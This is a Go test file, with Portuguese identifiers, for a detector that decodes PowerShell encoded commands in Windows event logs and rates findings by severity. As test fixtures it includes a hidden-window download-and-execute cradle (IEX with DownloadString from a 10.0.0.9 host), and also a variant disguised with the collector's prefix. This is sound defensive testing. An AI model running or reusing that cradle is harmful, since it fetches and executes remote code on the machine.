package analysis

import (
	"encoding/base64"
	"os"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

func codificarPS(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, 2*len(u))
	for i, c := range u {
		b[2*i], b[2*i+1] = byte(c), byte(c>>8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestComandoCodificado(t *testing.T) {
	enc := codificarPS("Write-Output 'PENTEFINO-LAB-W5 comando codificado'")
	casos := []struct {
		linha string
		quer  string
		ok    bool
	}{
		{`powershell.exe -NoProfile -EncodedCommand ` + enc, "Write-Output 'PENTEFINO-LAB-W5 comando codificado'", true},
		{`powershell -enc ` + enc, "Write-Output 'PENTEFINO-LAB-W5 comando codificado'", true},
		{`powershell -e "` + enc + `"`, "Write-Output 'PENTEFINO-LAB-W5 comando codificado'", true},
		{`C:\x\powershell.exe /EC ` + enc, "Write-Output 'PENTEFINO-LAB-W5 comando codificado'", true},
		{`powershell -nop -w hidden -eNcOdEd ` + strings.TrimRight(enc, "="), "Write-Output 'PENTEFINO-LAB-W5 comando codificado'", true},
		{`powershell.exe -NoProfile -File C:\Scripts\AAAAAAAAAAAAAAAAAAAAAAAA.ps1`, "", false},
		{`powershell.exe -ExecutionPolicy Bypass -Command Get-Process`, "", false},
		{`powershell.exe -InputFormat AAAAAAAAAAAAAAAAAAAAAAAA`, "", false},
		{`powershell.exe`, "", false},
	}
	for _, c := range casos {
		tem, ok := comandoCodificado(c.linha)
		if ok != c.ok || tem != c.quer {
			t.Errorf("%q: veio (%q, %v), esperado (%q, %v)", c.linha, tem, ok, c.quer, c.ok)
		}
	}
}

func TestAchadosPSCodificado(t *testing.T) {
	t0 := time.Date(2027, 1, 10, 12, 0, 0, 0, time.UTC)
	lab := `powershell.exe -NoProfile -EncodedCommand ` + codificarPS("Write-Output 'PENTEFINO-LAB-W5 comando codificado'")
	baixa := `powershell -nop -w hidden -enc ` + codificarPS("IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.9/a.ps1')")
	coletor := `powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand ` + codificarPS(prefixoDoColetor+"Get-CimInstance Win32_Process | ConvertTo-Csv")
	disfarce := `powershell -EncodedCommand ` + codificarPS(prefixoDoColetor+"IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.9/a.ps1')")
	inicios := []inicioPS{
		{t0, "a", lab},
		{t0, "a", lab}, // mesmo início do PowerShell, registrado duas vezes
		{t0.Add(time.Minute), "b", lab},
		{t0.Add(2 * time.Minute), "c", baixa},
		{t0.Add(3 * time.Minute), "d", coletor},
		{t0.Add(4 * time.Minute), "e", disfarce},
		{t0.Add(5 * time.Minute), "f", `powershell.exe -NoProfile -File C:\Scripts\rotina.ps1`},
	}
	as := achadosPSCodificado(inicios, "logs/evtx/Windows_PowerShell.evtx")
	if len(as) != 3 {
		t.Fatalf("esperados 3 achados (laboratório, download e disfarce), vieram %d: %+v", len(as), as)
	}
	por := map[string]Achado{}
	for _, a := range as {
		por[a.Evidencias[0].Trecho] = a
		if a.Regra != "win.evento.powershell_codificado" || a.Chave == "" || a.Horario == nil {
			t.Errorf("achado incompleto: %+v", a)
		}
	}
	var viuLab, viuBaixa, viuDisfarce bool
	for trecho, a := range por {
		switch {
		case strings.Contains(trecho, "PENTEFINO-LAB-W5"):
			viuLab = true
			if a.Severidade != Media || !strings.HasPrefix(trecho, "2 vezes") {
				t.Errorf("laboratório: severidade %v, trecho %q", a.Severidade, trecho)
			}
		case strings.Contains(trecho, prefixoDoColetor[:20]):
			viuDisfarce = true
			if a.Severidade < Alta {
				t.Errorf("script suspeito com o começo do coletor devia subir: %v", a.Severidade)
			}
		case strings.Contains(trecho, "DownloadString"):
			viuBaixa = true
			if a.Severidade < Alta {
				t.Errorf("download codificado devia subir: %v", a.Severidade)
			}
		}
	}
	if !viuLab || !viuBaixa || !viuDisfarce {
		t.Errorf("faltou achado: lab=%v download=%v disfarce=%v", viuLab, viuBaixa, viuDisfarce)
	}
	if len(achadosPSCodificado(inicios[4:5], "x")) != 0 {
		t.Error("a chamada da própria coleta não pode virar achado")
	}
}

// O começo dos scripts da coleta é repetido aqui para a análise não depender
// do pacote do coletor; este teste avisa se um dos dois mudar sozinho.
func TestPrefixoDoColetor(t *testing.T) {
	fonte, err := os.ReadFile("../collector/windows.go")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(fonte), `"`+prefixoDoColetor+`"`) {
		t.Error("prefixoDoColetor difere do que internal/collector/windows.go monta")
	}
}
